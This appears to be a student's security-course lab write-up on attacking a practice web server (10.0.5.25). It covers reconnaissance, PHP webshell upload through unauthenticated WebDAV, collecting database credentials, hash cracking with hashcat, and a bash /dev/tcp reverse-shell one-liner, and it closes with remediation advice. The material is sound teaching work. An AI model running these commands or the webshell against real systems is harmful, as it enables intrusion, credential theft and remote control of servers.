# Week 7 — Exploiting pippin.shire.org (10.0.5.25)

## Overview

This lab focuses on a full attack chain against a misconfigured Linux web server. Starting from active reconnaissance, we identify exploitable services, achieve remote code execution, escalate privileges via a sensitive internal data source, and crack an advanced hash to gain authorized user access.

---

## Quick Reference

| Field | Value |
|---|---|
| **Target** | pippin.shire.org / 10.0.5.25 |
| **Attacker** | Kali Linux |
| **Tools** | nmap, curl, gobuster/dirb, WebDAV (cadaver), PHP webshell, mysql client, hashcat |
| **Goal** | RCE → loot credentials → crack hash → authorized SSH access |

---

## Phase 1: Active Reconnaissance & Service Enumeration

### Step 1 — Port Scan with Nmap
```bash
sudo nmap -sV -sC -p- -T4 10.0.5.25 -oN pippin-scan.txt
```

| Flag | Meaning |
|---|---|
| `-sV` | Detect service versions |
| `-sC` | Run default scripts |
| `-p-` | Scan all 65535 ports |
| `-T4` | Aggressive timing |
| `-oN` | Save output to file |

| Port | State | Service | Version |
|---|---|---|---|
| 22/tcp | open | ssh | OpenSSH X.X |
| 80/tcp | open | http | Apache X.X.X |
| [other] | open | [service] | [version] |

> 📸 **Deliverable 1:** Screenshot of full nmap output showing all open ports, services, and versions.

---

### Step 2 — Interact with Services via Client Applications
```bash
# HTTP headers
curl -I http://10.0.5.25

# SSH banner
ssh 10.0.5.25   # Ctrl+C after banner

# Netcat banner grab for unknown ports
nc 10.0.5.25 [PORT]
```

Navigate to `http://10.0.5.25` in Firefox to view the hosted web application.

> 📸 **Deliverable 2:** Screenshots of each service responding — browser, curl headers, any other banners.

---

### Step 3 — Web Directory Enumeration
```bash
dirb http://10.0.5.25 -r

gobuster dir -u http://10.0.5.25 -w /usr/share/wordlists/dirb/common.txt
```

Look for `/webdav`, `/uploads`, `/files`, or admin panels.

> 📸 **Deliverable 3:** Annotated screenshot of the most interesting finding (likely `/webdav` returning a 401 or open listing). Explain why — a write-enabled WebDAV share on a web server allows arbitrary file upload → RCE.

---

## Phase 2: Remote Code Execution via Misconfigured WebDAV

### Step 4 — Upload a Test File

WebDAV is an HTTP extension that lets clients write files to a web server. If misconfigured with no auth, it's a trivial RCE vector.
```bash
# Check if PUT is allowed
curl -X OPTIONS http://10.0.5.25/webdav/ -v

# Create and upload a test file
echo "test file - dylan" > dylan_test.txt
curl -T dylan_test.txt http://10.0.5.25/webdav/dylan_test.txt

# Verify upload
curl http://10.0.5.25/webdav/dylan_test.txt
```

Or use `cadaver` for interactive WebDAV:
```bash
cadaver http://10.0.5.25/webdav/
# dav:/> put dylan_test.txt
# dav:/> ls
```

> 📸 **Deliverable 4:** Screenshots of the PUT command and the uploaded file accessible via browser or curl.

---

### Step 5 — Remote Code Execution via PHP Webshell

Since Apache serves the `/webdav` directory, any `.php` file uploaded there gets executed when browsed.
```bash
# Create webshell
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload
curl -T shell.php http://10.0.5.25/webdav/shell.php

# Test RCE
curl "http://10.0.5.25/webdav/shell.php?cmd=whoami"
# Expected: www-data

# Read /etc/passwd
curl "http://10.0.5.25/webdav/shell.php?cmd=cat+/etc/passwd"

# Filter for real login shells
curl "http://10.0.5.25/webdav/shell.php?cmd=cat+/etc/passwd" | grep -v nologin | grep -v false
```

> 📸 **Deliverable 5:** Screenshot of the webshell executing `cat /etc/passwd`. Annotate accounts of interest (users with real shells like `/bin/bash`). Explain the chain: unauthenticated WebDAV PUT → PHP executed by Apache → command injection via `$_GET["cmd"]`.

---

## Phase 3: Loot — Finding Sensitive Data

### Step 6 — Find Credentials in Web App Config Files
```bash
# List web root
curl "http://10.0.5.25/webdav/shell.php?cmd=ls+-la+/var/www/html"

# Find config files
curl "http://10.0.5.25/webdav/shell.php?cmd=find+/var/www+-name+'config*'+2>/dev/null"
curl "http://10.0.5.25/webdav/shell.php?cmd=find+/var/www+-name+'*.php'+2>/dev/null"

# Read them
curl "http://10.0.5.25/webdav/shell.php?cmd=cat+/var/www/html/config.php"
curl "http://10.0.5.25/webdav/shell.php?cmd=cat+/var/www/html/includes/config.php"
```

Look for database credentials stored in plaintext:
```php
// What to look for:
$db_host = 'localhost';
$db_user = 'webapp';
$db_pass = 'SomePassword123';
$db_name = 'appdb';
```

> 📸 **Deliverable 6:** Screenshot of the config file contents showing credentials. Explain the leverage — DB creds in a web app config allow direct connection to the internal MySQL service that wasn't exposed externally during nmap.

---

### Step 7 — SSH as an Authorized User, Capture User Flag
```bash
ssh [username]@10.0.5.25

# Once in:
whoami
id
find / -name "user-flag*" 2>/dev/null
cat ~/user-flag.txt
```

> 📸 **Deliverable 7:** Screenshot of the authenticated SSH session showing `whoami`, `id`, and the contents of the user-flag file.

---

## Phase 4: Elevation — Internal Database Enumeration

### Step 8 — Connect to Internal MySQL/MariaDB

The database is bound to localhost — not visible externally in nmap. Use creds from Deliverable 6:
```bash
mysql -u [db_user] -p[db_password] -h localhost [db_name]
```
```sql
-- Enumerate
SHOW DATABASES;
USE [db_name];
SHOW TABLES;
DESCRIBE users;
SELECT * FROM users;
```

One-liner via webshell:
```bash
curl "http://10.0.5.25/webdav/shell.php?cmd=mysql+-u+[user]+-p[pass]+[dbname]+-e+'SELECT+*+FROM+users;'"
```

**What to look for:** A `users` table with a username field and a hashed password field. The hash format will differ from Linux shadow (`$6$`) — likely bcrypt (`$2y$`), phpBB MD5 (`$P$`), or plain MD5.

> 📸 **Deliverable 8:** Screenshots of `SHOW TABLES`, `DESCRIBE users`, and `SELECT * FROM users`. Identify the hash format and note a new username + hash to crack.

---

## Phase 5: Advanced Hash Cracking

### Step 9 — Crack the Hash with Hashcat

**Identify the hash type:**
```bash
hashid '[paste hash here]'
```

| Hash format | Hashcat `-m` | Algorithm |
|---|---|---|
| `$2y$` or `$2b$` | `-m 3200` | bcrypt |
| `$P$` | `-m 400` | WordPress/phpBB MD5 |
| 32-char hex | `-m 0` | Plain MD5 |
| 40-char hex | `-m 100` | SHA-1 |
| `$apr1$` | `-m 1600` | Apache MD5 |
```bash
# Save hash to file
echo '[full hash string]' > pippin-hash.txt

# Crack with rockyou (adjust -m to match your hash type)
hashcat -m 3200 -a 0 pippin-hash.txt /usr/share/wordlists/rockyou.txt

# If using mask (password starts with lowercase 'p'):
hashcat -m 3200 -a 3 pippin-hash.txt p?l?l?l?l?l?l?l

# Show result after cracking
hashcat -m 3200 pippin-hash.txt --show
```

**Tips:**
- bcrypt is intentionally slow — expect a couple of hours on a VM. Run on a physical machine or use `--status` to monitor progress.
- Press `s` for status, `p` to pause, `q` to quit.
- The password starts with lowercase `p` and is in rockyou.txt.

> 📸 **Deliverable 9:** Screenshot of hashcat running and the final cracked result showing `hash:plaintext`.

---

## Cleanup

Remove all uploaded files before finishing:
```bash
curl -X DELETE http://10.0.5.25/webdav/shell.php
curl -X DELETE http://10.0.5.25/webdav/dylan_test.txt

# Verify
curl http://10.0.5.25/webdav/shell.php   # Should return 404
```

---

## Challenge: Reverse Shell (Apache User Context)
```bash
# Kali — set up listener
nc -lvnp 4444

# Trigger reverse shell via webshell
curl "http://10.0.5.25/webdav/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/[KALI-IP]/4444+0>%261'"
```

You'll receive an interactive shell running as `www-data`.

---

## Deliverable 10 — Tech Journal & Reflection

### Full Command Reference
```bash
# Recon
sudo nmap -sV -sC -p- -T4 10.0.5.25 -oN pippin-scan.txt
curl -I http://10.0.5.25
dirb http://10.0.5.25 -r

# WebDAV exploitation
curl -X OPTIONS http://10.0.5.25/webdav/ -v
curl -T dylan_test.txt http://10.0.5.25/webdav/dylan_test.txt
echo '<?php system($_GET["cmd"]); ?>' > shell.php
curl -T shell.php http://10.0.5.25/webdav/shell.php
curl "http://10.0.5.25/webdav/shell.php?cmd=whoami"
curl "http://10.0.5.25/webdav/shell.php?cmd=cat+/etc/passwd"

# Loot config
curl "http://10.0.5.25/webdav/shell.php?cmd=find+/var/www+-name+'config*'"
curl "http://10.0.5.25/webdav/shell.php?cmd=cat+/var/www/html/config.php"

# Database
mysql -u [user] -p[pass] -h localhost [dbname]

# Hash cracking
hashid '[hash]'
hashcat -m [mode] -a 0 pippin-hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m [mode] pippin-hash.txt --show

# Cleanup
curl -X DELETE http://10.0.5.25/webdav/shell.php
curl -X DELETE http://10.0.5.25/webdav/dylan_test.txt
```

---

### Admin Mistakes & Remediation

**1. WebDAV enabled with no authentication**
- *Mistake:* WebDAV was left open (or with default creds), allowing unauthenticated file uploads.
- *Fix:* Disable WebDAV if not needed (`a2dismod dav dav_fs`). If required, enforce strong authentication and restrict upload directory to non-executable file types.

**2. PHP execution in the WebDAV upload directory**
- *Mistake:* Apache executed PHP files in the same directory as WebDAV uploads — making a `.php` upload instant RCE.
- *Fix:* Add `php_admin_flag engine off` and `Options -ExecCGI` to the WebDAV directory block, or store uploads outside the web root entirely.

**3. Database credentials in a world-readable config file**
- *Mistake:* The web app stored its DB password in a PHP config file readable by `www-data`. Once RCE was achieved as `www-data`, reading the config was trivial.
- *Fix:* Store credentials in environment variables or outside the web root. Restrict config file permissions appropriately.

**4. MySQL database user over-privileged**
- *Mistake:* The DB user had access to tables beyond what the application needed, enabling full enumeration of user data.
- *Fix:* Principle of least privilege — grant only `SELECT/INSERT/UPDATE` on the specific tables the app uses. Never use `ALL PRIVILEGES` for application accounts.

**5. Weak password stored with a crackable algorithm**
- *Mistake:* The password hash in the database was crackable with rockyou.txt, meaning the underlying password was too common or too short.
- *Fix:* Enforce a strong password policy and use bcrypt with cost ≥ 12 for password storage. Even with rockyou, high-cost bcrypt makes cracking take orders of magnitude longer on a VM.